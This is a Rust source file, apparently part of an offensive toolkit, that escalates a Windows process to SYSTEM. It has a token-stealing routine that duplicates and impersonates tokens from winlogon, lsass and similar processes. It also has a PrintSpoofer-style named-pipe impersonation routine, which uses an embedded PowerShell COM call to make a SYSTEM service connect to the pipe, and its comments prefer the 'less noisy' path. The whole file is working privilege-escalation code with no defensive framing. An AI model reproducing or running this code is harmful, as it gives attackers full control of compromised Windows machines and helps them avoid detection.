use windows_sys::Win32::Foundation::*;
use windows_sys::Win32::System::Threading::*;
use windows_sys::Win32::Security::{TOKEN_ALL_ACCESS, TOKEN_DUPLICATE, TOKEN_QUERY};

#[link(name = "advapi32")]
extern "system" {
    fn OpenProcessToken(ProcessHandle: HANDLE, DesiredAccess: u32, TokenHandle: *mut HANDLE) -> BOOL;
    fn DuplicateTokenEx(
        hExistingToken: HANDLE,
        dwDesiredAccess: u32,
        lpTokenAttributes: *const std::ffi::c_void,
        ImpersonationLevel: i32,
        TokenType: i32,
        phNewToken: *mut HANDLE,
    ) -> BOOL;
    fn ImpersonateLoggedOnUser(hToken: HANDLE) -> BOOL;
    fn RevertToSelf() -> BOOL;
}

#[link(name = "kernel32")]
extern "system" {
    fn CreateNamedPipeW(
        lpName: *const u16,
        dwOpenMode: u32,
        dwPipeMode: u32,
        nMaxInstances: u32,
        nOutBufferSize: u32,
        nInBufferSize: u32,
        nDefaultTimeOut: u32,
        lpSecurityAttributes: *const std::ffi::c_void,
    ) -> HANDLE;
    fn ConnectNamedPipe(hNamedPipe: HANDLE, lpOverlapped: *mut std::ffi::c_void) -> BOOL;
}

#[link(name = "advapi32")]
extern "system" {
    fn ImpersonateNamedPipeClient(hNamedPipe: HANDLE) -> BOOL;
}

const SECURITY_IMPERSONATION: i32 = 2;
const TOKEN_TYPE_IMPERSONATION: i32 = 2;

/// Standard token stealing via SeDebugPrivilege
pub fn steal_token(target_pid: u32) -> bool {
    unsafe {
        crate::utils::win32::enable_privilege("SeDebugPrivilege");
        crate::utils::win32::enable_privilege("SeImpersonatePrivilege");

        let process = OpenProcess(PROCESS_QUERY_INFORMATION, 0, target_pid);
        if process == 0 { return false; }

        let mut token: HANDLE = 0;
        if OpenProcessToken(process, TOKEN_DUPLICATE | TOKEN_QUERY, &mut token) == 0 {
            CloseHandle(process);
            return false;
        }

        let mut dup: HANDLE = 0;
        let ok = DuplicateTokenEx(
            token,
            TOKEN_ALL_ACCESS,
            std::ptr::null(),
            SECURITY_IMPERSONATION,
            TOKEN_TYPE_IMPERSONATION,
            &mut dup,
        );
        CloseHandle(token);
        CloseHandle(process);

        if ok == 0 || dup == 0 { return false; }
        
        let result = ImpersonateLoggedOnUser(dup) != 0;
        if !result { CloseHandle(dup); }
        result
    }
}

/// PrintSpoofer technique: Named pipe impersonation
/// Does not require SeDebugPrivilege, only SeImpersonatePrivilege (common in IIS/SQL service accounts)
pub fn escalate_via_named_pipe() -> bool {
    unsafe {
        if !crate::utils::win32::enable_privilege("SeImpersonatePrivilege") {
            return false;
        }
        
        let pipe_name = r"\\.\pipe\phantom_elevate";
        let pipe_w = crate::utils::win32::to_wstring(pipe_name);
        
        let h_pipe = CreateNamedPipeW(
            pipe_w.as_ptr(),
            3, // PIPE_ACCESS_DUPLEX
            0, // PIPE_TYPE_BYTE
            1, // Max instances
            1024, 1024, 0, std::ptr::null()
        );

        if h_pipe == INVALID_HANDLE_VALUE { return false; }

        // Spawn a thread to coerce SYSTEM connection
        // We use the Printer Spooler service via PowerShell to trigger the connection
        std::thread::spawn(|| {
            std::thread::sleep(std::time::Duration::from_millis(500));
            
            // This triggers the Spooler service (runs as SYSTEM) to access our pipe
            let script = r#"
                $type = [Type]::GetTypeFromCLSID("{854A20FB-2D44-457D-992F-EF13785D2B2C}")
                $obj = [Activator]::CreateInstance($type)
                try { $obj.GetType().InvokeMember("Update", [Reflection.BindingFlags]::InvokeMethod, $null, $obj, @("\\localhost\pipe\phantom_elevate")) } catch {}
            "#;
            crate::utils::win32::run_powershell(script);
        });

        // Wait for the connection
        if ConnectNamedPipe(h_pipe, std::ptr::null_mut()) != 0 {
            if ImpersonateNamedPipeClient(h_pipe) != 0 {
                // We are now SYSTEM
                return true;
            }
        }
        
        CloseHandle(h_pipe);
        false
    }
}

pub fn escalate_to_system() -> bool {
    // Try PrintSpoofer technique first (less noisy)
    if escalate_via_named_pipe() {
        return true;
    }

    // Fall back to token stealing
    let targets = ["winlogon.exe", "lsass.exe", "spoolsv.exe", "services.exe"];
    for target in targets {
        if let Some(pid) = crate::utils::process::find_pid(target) {
            if steal_token(pid) {
                return true;
            }
        }
    }
    false
}

#[allow(dead_code)]
pub fn revert() -> bool {
    unsafe { RevertToSelf() != 0 }
}
